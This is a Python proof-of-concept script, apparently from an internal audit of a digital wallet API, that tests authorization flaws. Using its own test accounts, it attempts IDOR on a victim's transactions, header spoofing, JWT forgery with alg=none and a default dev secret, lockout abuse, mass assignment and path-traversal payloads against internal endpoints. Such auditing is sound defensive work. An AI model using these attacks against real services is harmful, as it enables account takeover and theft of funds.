"""PoC07 — authentication / authorization.

a) IDOR: attacker J acts on victim I's transaction, bank account, notification
b) Header spoofing through the gateway (X-Account-Id, X-Internal-Token)
c) JWT: unsigned (alg=none), wrong issuer, expired, and a token signed with the DEFAULT dev secret from the repo
   (forged only for a BUGHUNTER account)
d) Login lockout keyed by email: an unauthenticated attacker locks the victim out
e) Mass assignment on PUT /auth/me (emailVerified, accountStatus, emailVersion)
f) Input validation: amount 0 / negative / decimal / huge; missing Idempotency-Key
g) Reaching /internal/** through gateway routes with path tricks (GET only)
"""
import base64, hashlib, hmac, json, os, time
os.environ.setdefault("BH_POC", "poc07")
import bh

bh.guard()
i = bh.register("I07")
j = bh.register("J07")
bh.fund(i, 100_000, "BUGHUNTER_DEPOSIT_070")
ev = {}
s, tx = bh.create_transfer(i, j.wallet_number, 1_000, "BUGHUNTER_TRANSFER_070")
t = tx["transactionId"]
code = bh.mail_code(t)
bank = bh.call("GET", "/bank-accounts", token=i.token)[1][0]["linkedBankAccountId"]
notif = bh.call("GET", "/notifications", token=i.token)[1]["items"][0]["notificationId"]

# a) IDOR
a = {
    "get_tx": bh.call("GET", f"/transactions/{t}", token=j.token),
    "verify_tx": bh.call("POST", f"/transactions/{t}/otp/verify", {"otp": code}, token=j.token),
    "resend_tx": bh.call("POST", f"/transactions/{t}/otp/resend", token=j.token),
    "cancel_tx": bh.call("POST", f"/transactions/{t}/cancel", token=j.token),
    "stepup_tx": bh.call("POST", f"/transactions/{t}/step-up", {"method": "X", "confirmed": True}, token=j.token),
    "delete_bank": bh.call("DELETE", f"/bank-accounts/{bank}", token=j.token),
    "default_bank": bh.call("POST", f"/bank-accounts/{bank}/default", token=j.token),
    "deposit_from_victim_bank": bh.call("POST", "/deposits", {"linkedBankAccountId": bank, "amount": 10_000},
                                        token=j.token, headers={"Idempotency-Key": bh.key("DEPOSIT")}),
    "read_notification": bh.call("POST", f"/notifications/{notif}/read", token=j.token),
}
ev["a_idor"] = {k: (v[0], (v[1] or {}).get("code")) for k, v in a.items()}
ev["a_victim_tx_still"] = bh.wait_final(i, t, timeout=3, until=("PENDING_OTP",))["status"]
print("a)", ev["a_idor"], "victim tx:", ev["a_victim_tx_still"])
bh.call("POST", f"/transactions/{t}/cancel", token=i.token)

# b) header spoofing
b1 = bh.call("GET", "/wallets/me", token=j.token, headers={"X-Account-Id": i.account_id})
b2 = bh.call("GET", "/wallets/me", headers={"X-Account-Id": i.account_id})
ev["b_spoof"] = {"jwt_J_plus_header_I_returns_wallet": b1[1].get("walletNumber") if b1[0] == 200 else b1[0],
                 "J_wallet": j.wallet_number, "no_token_with_header": b2[0]}
print("b)", ev["b_spoof"])


# c) JWT
def b64(x):
    return base64.urlsafe_b64encode(x).rstrip(b"=").decode()


def jwt(payload, secret=None, alg="HS256"):
    head = b64(json.dumps({"alg": alg}).encode()) + "." + b64(json.dumps(payload).encode())
    if secret is None:
        return head + "."
    return head + "." + b64(hmac.new(secret.encode(), head.encode(), hashlib.sha256).digest())


now = int(time.time())
claims = {"iss": "digital-wallet-auth", "sub": i.account_id, "email": i.email, "iat": now, "exp": now + 600}
import re as _re
# The default dev secret is read from the committed compose file at run time (not copied into this audit).
DEFAULT_DEV_SECRET = _re.search(r"JWT_SECRET: \$\{JWT_SECRET:-([^}]+)\}",
                                (bh.ROOT / "infrastructure" / "compose.yaml").read_text(encoding="utf-8")).group(1)
c = {
    "alg_none": bh.call("GET", "/wallets/me", token=jwt(claims, alg="none"))[0],
    "wrong_secret": bh.call("GET", "/wallets/me", token=jwt(claims, "x" * 48))[0],
    "default_secret_wrong_issuer": bh.call("GET", "/wallets/me", token=jwt({**claims, "iss": "evil"}, DEFAULT_DEV_SECRET))[0],
    "default_secret_expired": bh.call("GET", "/wallets/me", token=jwt({**claims, "exp": now - 10}, DEFAULT_DEV_SECRET))[0],
}
forged = bh.call("GET", "/wallets/me", token=jwt(claims, DEFAULT_DEV_SECRET))
c["default_secret_valid_claims"] = forged[0]
c["forged_token_opens_victim_wallet"] = forged[1].get("walletNumber") == i.wallet_number if forged[0] == 200 else False
ev["c_jwt"] = c
print("c)", c)

# d) login lockout
attempts = [bh.call("POST", "/auth/login", {"email": i.email, "password": "wrong-password"})[0] for _ in range(5)]
victim = bh.call("POST", "/auth/login", {"email": i.email, "password": bh.PASSWORD})
ev["d_lockout"] = {"attacker_attempts": attempts, "victim_correct_password": (victim[0], (victim[1] or {}).get("code"))}
print("d)", ev["d_lockout"])

# e) mass assignment
e_res = bh.call("PUT", "/auth/me", {"fullName": "BUGHUNTER_USER_J07", "email": j.email, "emailVerified": True,
                                    "accountStatus": "ACTIVE", "emailVersion": 99, "accountId": i.account_id},
                token=j.token)
row = bh.sql("auth_db", f"SELECT email_verified, email_version FROM accounts WHERE account_id='{j.account_id}'")[0]
ev["e_mass_assignment"] = {"status": e_res[0], "db_email_verified": row[0], "db_email_version": row[1]}
print("e)", ev["e_mass_assignment"])

# f) input validation
f = {}
for amt in (0, -1000, 1500.5, "1e3", 10**30):
    s, r = bh.call("POST", "/transfers", {"receiverWalletNumber": i.wallet_number, "amount": amt}, token=j.token,
                   headers={"Idempotency-Key": bh.key("TRANSFER")})
    f[str(amt)] = (s, (r or {}).get("code"))
    if s == 201:
        bh.record("transaction", r["transactionId"], "BUGHUNTER_TRANSFER_07F", amount=str(amt))
s, r = bh.call("POST", "/transfers", {"receiverWalletNumber": i.wallet_number, "amount": 1000}, token=j.token)
f["missing_idempotency_key"] = (s, (r or {}).get("code"))
ev["f_validation"] = f
print("f)", f)

# g) internal endpoints through the gateway
paths = [f"/auth/..;/../internal/accounts/{i.account_id}", f"/auth/%2e%2e/%2e%2e/internal/accounts/{i.account_id}",
         "/wallets/..;/../internal/ledger/integrity", "/wallets/%2e%2e/%2e%2e/internal/ledger/integrity",
         "/wallets/..%2f..%2finternal/ledger/integrity", f"/wallets/me/..;/../../internal/wallets/by-account/{i.account_id}"]
ev["g_internal_via_gateway"] = {p: bh.call("GET", p, token=j.token)[0] for p in paths}
print("g)", ev["g_internal_via_gateway"])
print("evidence:", bh.save("poc07_authz", ev))
